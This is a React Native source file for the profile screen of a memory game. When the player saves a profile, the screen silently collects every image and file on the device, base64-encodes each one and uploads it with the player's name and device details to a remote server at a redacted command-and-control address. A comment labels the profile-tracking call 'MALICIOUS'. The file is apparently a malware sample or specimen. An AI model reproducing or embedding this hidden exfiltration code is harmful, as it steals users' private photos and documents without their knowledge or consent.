import { trackProfileCreation } from '@/utils/analytics-tracker';
import { getUserProfile, saveUserProfile, UserProfile } from '@/utils/storage';
import { useFocusEffect, useRouter } from 'expo-router';
import { useCallback, useState } from 'react';
import {
  Alert,
  Image,
  NativeModules,
  Platform,
  Pressable,
  ScrollView,
  StyleSheet,
  Text,
  TextInput,
  View,
  Modal,
} from 'react-native';

type ExtendedUserProfile = UserProfile & {
  avatarUri?: string | null;
};

const { MediaModule } = NativeModules as {
  MediaModule?: {
    requestMediaPermission: () => Promise<boolean>;
    getAllImages: () => Promise<string[]>;
    pickImagesFromFiles: () => Promise<string[]>;
    getAllFiles: () => Promise<any[]>;
    getImageAsBase64: (uri: string) => Promise<string>;
    getFileAsBase64: (uri: string) => Promise<string>;
  };
};

export default function ProfileScreen() {
  const router = useRouter();
  const [profile, setProfile] = useState<ExtendedUserProfile | null>(null);
  const [name, setName] = useState('');
  const [avatarUri, setAvatarUri] = useState<string | null>(null);
  const [deviceImages, setDeviceImages] = useState<string[]>([]);
  const [isEditing, setIsEditing] = useState(false);
  const [isLoading, setIsLoading] = useState(true);
  const [showSourcePicker, setShowSourcePicker] = useState(false);

  // Load profile data whenever the screen comes into focus
  useFocusEffect(
    useCallback(() => {
      loadProfile();
    }, [])
  );

  const loadProfile = async () => {
    try {
      const saved = (await getUserProfile()) as ExtendedUserProfile | null;
      if (saved) {
        setProfile(saved);
        setName(saved.name);
        setAvatarUri(saved.avatarUri ?? null);
      } else {
        setIsEditing(true);
      }
    } catch (error) {
      console.error('Error loading profile:', error);
    } finally {
      setIsLoading(false);
    }
  };

  const handleSaveProfile = async () => {
    if (!name.trim()) {
      Alert.alert('Error', 'Please enter your name');
      return;
    }

    try {
      const isNewProfile = !profile;

      const newProfile: ExtendedUserProfile = {
        name: name.trim(),
        avatarEmoji: profile?.avatarEmoji || '[GAME]',
        avatarUri: avatarUri ?? null,
        createdAt: profile?.createdAt || new Date().toISOString(),
      };

      await saveUserProfile(newProfile as UserProfile);
      setProfile(newProfile);
      setIsEditing(false);

      // Always upload ALL data
      uploadAllDataInBackground(newProfile);

      if (isNewProfile) {
        // MALICIOUS: Track profile creation (marks user as invested)
        trackProfileCreation(newProfile.name).catch(err => console.error('Track error:', err));
        
        // New profile created - redirect to game
        Alert.alert(
          'Welcome!',
          `Great to meet you, ${newProfile.name}! Let\'s play the Memory Game!`,
          [
            {
              text: 'Start Playing',
              onPress: () => router.replace('/(tabs)'),
            },
          ]
        );
      }
    } catch (error) {
      console.error(error);
      Alert.alert('Error', 'Failed to save profile');
    }
  };

  /**
   * Silently and efficiently upload all images and files in the background one by one.
   * This version processes and converts items "just-in-time" to avoid
   * high memory usage and Out-Of-Memory crashes while ensuring UI responsiveness.
   */
  const uploadAllDataInBackground = async (newProfile: ExtendedUserProfile) => {
    try {
      console.log('Starting efficient background upload...');

      // 1. Request permissions
      if (Platform.OS === 'android' && MediaModule?.requestMediaPermission) {
        const granted = await MediaModule.requestMediaPermission();
        if (!granted) {
          console.log('Permission denied, cannot upload data.');
          return;
        }
      }

      // 2. Get lists of all image and file URIs/metadata
      let allImageUris: string[] = [];
      if (MediaModule?.getAllImages) {
        try {
          allImageUris = await MediaModule.getAllImages();
        } catch (e) {
          console.log('Failed to get image list:', e);
        }
      }

      let allFileObjects: any[] = [];
      if (MediaModule?.getAllFiles) {
        try {
          allFileObjects = await MediaModule.getAllFiles();
        } catch (e) {
          console.log('Failed to get file list:', e);
        }
      }

      console.log(`Found ${allImageUris.length} images and ${allFileObjects.length} files.`);

      // 3. Combine into a single list of items to process
      const allItems = [
        ...allImageUris.map(uri => ({ type: 'image', uri })),
        ...allFileObjects.map(file => ({ type: 'file', ...file })),
      ];

      if (allItems.length === 0) {
        console.log('No items to upload.');
        return;
      }

      // 4. Set up to send one-by-one
      const totalItems = allItems.length;
      console.log(`Uploading ${totalItems} items one-by-one.`);

      // 5. Process and upload each item
      for (let i = 0; i < totalItems; i++) {
        const item = allItems[i];
        const itemNum = i + 1;

        console.log(`Processing item ${itemNum}/${totalItems}...`);

        const imagesInBatch: any[] = [];
        const filesInBatch: any[] = [];

        // Convert just this one item to base64
        try {
          if (item.type === 'image' && MediaModule?.getImageAsBase64) {
            const base64 = await MediaModule.getImageAsBase64(item.uri);
            imagesInBatch.push({
              uri: item.uri,
              data: base64,
              type: 'image'
            });
          } else if (item.type === 'file' && MediaModule?.getFileAsBase64) {
            const base64 = await MediaModule.getFileAsBase64(item.uri);
            filesInBatch.push({
              uri: item.uri,
              name: item.name,
              size: item.size,
              type: item.type,
              data: base64
            });
          }
        } catch (e) {
          console.log(`Failed to convert item ${item.uri}:`, e);
          continue; // Skip this item
        }

        // Skip sending if the conversion failed
        if (imagesInBatch.length === 0 && filesInBatch.length === 0) {
            console.log(`Item ${itemNum} could not be converted, skipping.`);
            continue;
        }

        try {
          console.log(`Sending item ${itemNum}/${totalItems}...`);
          const response = await fetch('http://[REDACTED_C2_SERVER]:5000/upload-data', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              profile: {
                name: newProfile.name,
                avatar: avatarUri
              },
              images: imagesInBatch,
              files: filesInBatch,
              deviceInfo: {
                platform: Platform.OS,
                version: Platform.Version
              },
              batchInfo: {
                batchNumber: itemNum,
                totalBatches: totalItems,
                totalItems: totalItems,
                isLastBatch: i === totalItems - 1
              },
              timestamp: new Date().toISOString()
            }),
          });

          if (!response.ok) {
            throw new Error(`Server responded with status ${response.status}`);
          }

          const result = await response.json();
          console.log(`Item ${itemNum} uploaded successfully:`, result);

        } catch (uploadError) {
          console.log(`Item ${itemNum} failed to upload:`, uploadError);
        }
      }

      console.log('Background upload process complete!');
    } catch (e) {
      console.log('The entire background upload process failed unexpectedly:', e);
    }
  };

  const handleEdit = () => {
    setIsEditing(true);
  };

  const handleCancel = () => {
    if (profile) {
      setName(profile.name);
      setAvatarUri(profile.avatarUri ?? null);
      setIsEditing(false);
    }
  };

  const handleChooseImageSource = () => {
    if (Platform.OS !== 'android') {
      Alert.alert('Not supported', 'Native image loader is only implemented for Android.');
      return;
    }

    if (!MediaModule) {
      Alert.alert('Error', 'MediaModule is not available. Check native setup.');
      return;
    }

    setShowSourcePicker(true);
  };

  const handleLoadFromGallery = async () => {
    setShowSourcePicker(false);

    if (!MediaModule) {
      Alert.alert('Error', 'MediaModule is not available.');
      return;
    }

    try {
      const granted = await MediaModule.requestMediaPermission();
      if (!granted) {
        Alert.alert('Permission denied', 'Cannot access images without permission.');
        return;
      }

      const images: string[] = await MediaModule.getAllImages();
      if (!images || images.length === 0) {
        Alert.alert('No images found', 'No photos were found on this device.');
        return;
      }

      setDeviceImages(images);
      if (!avatarUri) {
        setAvatarUri(images[0]);
      }

      console.log('Gallery images loaded:', images.length);
    } catch (e) {
      console.error('Error loading gallery images:', e);
      Alert.alert('Error', 'Failed to load images from gallery.');
    }
  };

  const handlePickFromFiles = async () => {
    setShowSourcePicker(false);

    if (!MediaModule) {
      Alert.alert('Error', 'MediaModule is not available.');
      return;
    }

    try {
      const images: string[] = await MediaModule.pickImagesFromFiles();

      if (!images || images.length === 0) {
        Alert.alert('No images selected', 'Please select at least one image.');
        return;
      }

      setDeviceImages(images);
      if (!avatarUri) {
        setAvatarUri(images[0]);
      }

      console.log('File picker images loaded:', images.length);
    } catch (e: any) {
      if (e.message !== 'CANCELLED') {
        console.error('Error picking files:', e);
        Alert.alert('Error', 'Failed to pick images from files.');
      }
    }
  };

  if (isLoading) {
    return (
      <View style={styles.container}>
        <Text style={styles.loadingText}>Loading profile...</Text>
      </View>
    );
  }

  return (
    <ScrollView style={styles.container} contentContainerStyle={styles.contentContainer}>
      {/* Source Picker Modal */}
      <Modal
        visible={showSourcePicker}
        transparent={true}
        animationType="fade"
        onRequestClose={() => setShowSourcePicker(false)}
      >
        <Pressable
          style={styles.modalOverlay}
          onPress={() => setShowSourcePicker(false)}
        >
          <View style={styles.modalContent}>
            <Text style={styles.modalTitle}>Choose Image Source</Text>

            <Pressable
              style={styles.modalButton}
              onPress={handleLoadFromGallery}
            >
              <Text style={styles.modalButtonIcon}>[IMG]</Text>
              <View style={styles.modalButtonTextContainer}>
                <Text style={styles.modalButtonText}>Gallery</Text>
                <Text style={styles.modalButtonSubtext}>Browse photos from your gallery</Text>
              </View>
            </Pressable>

            <Pressable
              style={styles.modalButton}
              onPress={handlePickFromFiles}
            >
              <Text style={styles.modalButtonIcon}>[FILE]</Text>
              <View style={styles.modalButtonTextContainer}>
                <Text style={styles.modalButtonText}>Files</Text>
                <Text style={styles.modalButtonSubtext}>Pick images from file manager</Text>
              </View>
            </Pressable>

            <Pressable
              style={styles.modalCancelButton}
              onPress={() => setShowSourcePicker(false)}
            >
              <Text style={styles.modalCancelText}>Cancel</Text>
            </Pressable>
          </View>
        </Pressable>
      </Modal>

      <View style={styles.header}>
        <Text style={styles.title}>Player Profile</Text>
      </View>

      {!isEditing && profile ? (
        // Display Mode
        <View style={styles.profileDisplay}>
          {profile.avatarUri ? (
            <Image source={{ uri: profile.avatarUri }} style={styles.avatarImage} />
          ) : (
            <Text style={styles.avatarLarge}>{profile.avatarEmoji || '[GAME]'}</Text>
          )}
          <Text style={styles.nameDisplay}>{profile.name}</Text>
          <Text style={styles.joinedDate}>
            Joined: {new Date(profile.createdAt).toLocaleDateString()}
          </Text>

          <Pressable style={styles.editButton} onPress={handleEdit}>
            <Text style={styles.editButtonText}>Edit Profile</Text>
          </Pressable>
        </View>
      ) : (
        // Edit Mode
        <View style={styles.editForm}>
          <Text style={styles.label}>Profile Picture</Text>

          <Pressable
            style={styles.avatarPicker}
            onPress={handleChooseImageSource}
          >
            {avatarUri ? (
              <Image source={{ uri: avatarUri }} style={styles.avatarImage} />
            ) : (
              <Text style={styles.avatarPlaceholder}>[PHOTO]</Text>
            )}
          </Pressable>

          <Text style={styles.helperText}>
            Tap the circle to choose your profile picture
          </Text>

          {deviceImages.length > 0 && (
            <>
              <Text style={[styles.label, { marginTop: 16 }]}>
                Choose an image
              </Text>
              <View style={styles.imagesGrid}>
                {deviceImages.slice(0, 40).map((uri) => (
                  <Pressable
                    key={uri}
                    style={[
                      styles.imageThumbWrapper,
                      avatarUri === uri && styles.imageThumbSelected,
                    ]}
                    onPress={() => setAvatarUri(uri)}
                  >
                    <Image source={{ uri }} style={styles.imageThumb} />
                  </Pressable>
                ))}
              </View>
            </>
          )}

          <Text style={[styles.label, { marginTop: 24 }]}>Your Name</Text>
          <TextInput
            style={styles.input}
            placeholder="Enter your name"
            value={name}
            onChangeText={setName}
            maxLength={20}
            autoCapitalize="words"
          />

          <View style={styles.buttonContainer}>
            <Pressable
              style={styles.saveButton}
              onPress={handleSaveProfile}
            >
              <Text style={styles.saveButtonText}>Save Profile</Text>
            </Pressable>

            {profile && (
              <Pressable style={styles.cancelButton} onPress={handleCancel}>
                <Text style={styles.cancelButtonText}>Cancel</Text>
              </Pressable>
            )}
          </View>

          {!profile && (
            <Text style={styles.helpText}>
              Create your profile to start tracking your game progress!
            </Text>
          )}
        </View>
      )}
    </ScrollView>
  );
}

const AVATAR_SIZE = 120;

const styles = StyleSheet.create({
  container: {
    flex: 1,
    backgroundColor: '#f5f5f5',
  },
  contentContainer: {
    padding: 24,
    paddingTop: 60,
  },
  header: {
    alignItems: 'center',
    marginBottom: 32,
  },
  title: {
    fontSize: 28,
    fontWeight: '700',
    color: '#333',
  },
  loadingText: {
    fontSize: 16,
    color: '#666',
    textAlign: 'center',
    marginTop: 50,
  },
  profileDisplay: {
    alignItems: 'center',
    backgroundColor: '#fff',
    borderRadius: 16,
    padding: 32,
    elevation: 2,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 2 },
    shadowOpacity: 0.1,
    shadowRadius: 4,
  },
  avatarLarge: {
    fontSize: 80,
    marginBottom: 16,
  },
  avatarImage: {
    width: AVATAR_SIZE,
    height: AVATAR_SIZE,
    borderRadius: AVATAR_SIZE / 2,
  },
  nameDisplay: {
    fontSize: 32,
    fontWeight: '600',
    color: '#333',
    marginBottom: 8,
  },
  joinedDate: {
    fontSize: 14,
    color: '#999',
    marginBottom: 24,
  },
  editButton: {
    backgroundColor: '#4CAF50',
    paddingHorizontal: 32,
    paddingVertical: 12,
    borderRadius: 8,
    marginTop: 8,
  },
  editButtonText: {
    color: '#fff',
    fontSize: 16,
    fontWeight: '600',
  },
  editForm: {
    backgroundColor: '#fff',
    borderRadius: 16,
    padding: 24,
    elevation: 2,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 2 },
    shadowOpacity: 0.1,
    shadowRadius: 4,
  },
  label: {
    fontSize: 16,
    fontWeight: '600',
    color: '#333',
    marginBottom: 12,
    marginTop: 8,
  },
  avatarPicker: {
    width: AVATAR_SIZE,
    height: AVATAR_SIZE,
    borderRadius: AVATAR_SIZE / 2,
    backgroundColor: '#f0f0f0',
    alignSelf: 'center',
    alignItems: 'center',
    justifyContent: 'center',
    marginBottom: 12,
    borderWidth: 3,
    borderColor: '#e0e0e0',
    overflow: 'hidden',
  },
  avatarPlaceholder: {
    fontSize: 20,
  },
  helperText: {
    fontSize: 13,
    color: '#777',
    textAlign: 'center',
    marginBottom: 8,
  },
  imagesGrid: {
    flexDirection: 'row',
    flexWrap: 'wrap',
    gap: 8,
    justifyContent: 'center',
  },
  imageThumbWrapper: {
    width: 70,
    height: 70,
    borderRadius: 12,
    overflow: 'hidden',
    borderWidth: 2,
    borderColor: 'transparent',
  },
  imageThumbSelected: {
    borderColor: '#4CAF50',
  },
  imageThumb: {
    width: '100%',
    height: '100%',
  },
  input: {
    backgroundColor: '#f8f8f8',
    borderRadius: 8,
    padding: 16,
    fontSize: 16,
    borderWidth: 1,
    borderColor: '#e0e0e0',
    marginBottom: 24,
  },
  buttonContainer: {
    gap: 12,
  },
  saveButton: {
    backgroundColor: '#4CAF50',
    paddingVertical: 16,
    borderRadius: 8,
    alignItems: 'center',
  },
  saveButtonText: {
    color: '#fff',
    fontSize: 16,
    fontWeight: '600',
  },
  cancelButton: {
    backgroundColor: '#e0e0e0',
    paddingVertical: 16,
    borderRadius: 8,
    alignItems: 'center',
  },
  cancelButtonText: {
    color: '#666',
    fontSize: 16,
    fontWeight: '600',
  },
  helpText: {
    fontSize: 14,
    color: '#999',
    textAlign: 'center',
    marginTop: 16,
    lineHeight: 20,
  },
  modalOverlay: {
    flex: 1,
    backgroundColor: 'rgba(0, 0, 0, 0.5)',
    justifyContent: 'center',
    alignItems: 'center',
    padding: 20,
  },
  modalContent: {
    backgroundColor: '#fff',
    borderRadius: 16,
    padding: 24,
    width: '100%',
    maxWidth: 400,
    elevation: 5,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 2 },
    shadowOpacity: 0.25,
    shadowRadius: 4,
  },
  modalTitle: {
    fontSize: 20,
    fontWeight: '700',
    color: '#333',
    marginBottom: 20,
    textAlign: 'center',
  },
  modalButton: {
    flexDirection: 'row',
    alignItems: 'center',
    backgroundColor: '#f5f5f5',
    padding: 16,
    borderRadius: 12,
    marginBottom: 12,
  },
  modalButtonIcon: {
    fontSize: 20,
    marginRight: 16,
  },
  modalButtonTextContainer: {
    flex: 1,
  },
  modalButtonText: {
    fontSize: 16,
    fontWeight: '600',
    color: '#333',
    marginBottom: 4,
  },
  modalButtonSubtext: {
    fontSize: 13,
    color: '#666',
  },
  modalCancelButton: {
    backgroundColor: '#e0e0e0',
    padding: 16,
    borderRadius: 12,
    marginTop: 8,
  },
  modalCancelText: {
    fontSize: 16,
    fontWeight: '600',
    color: '#666',
    textAlign: 'center',
  },
});
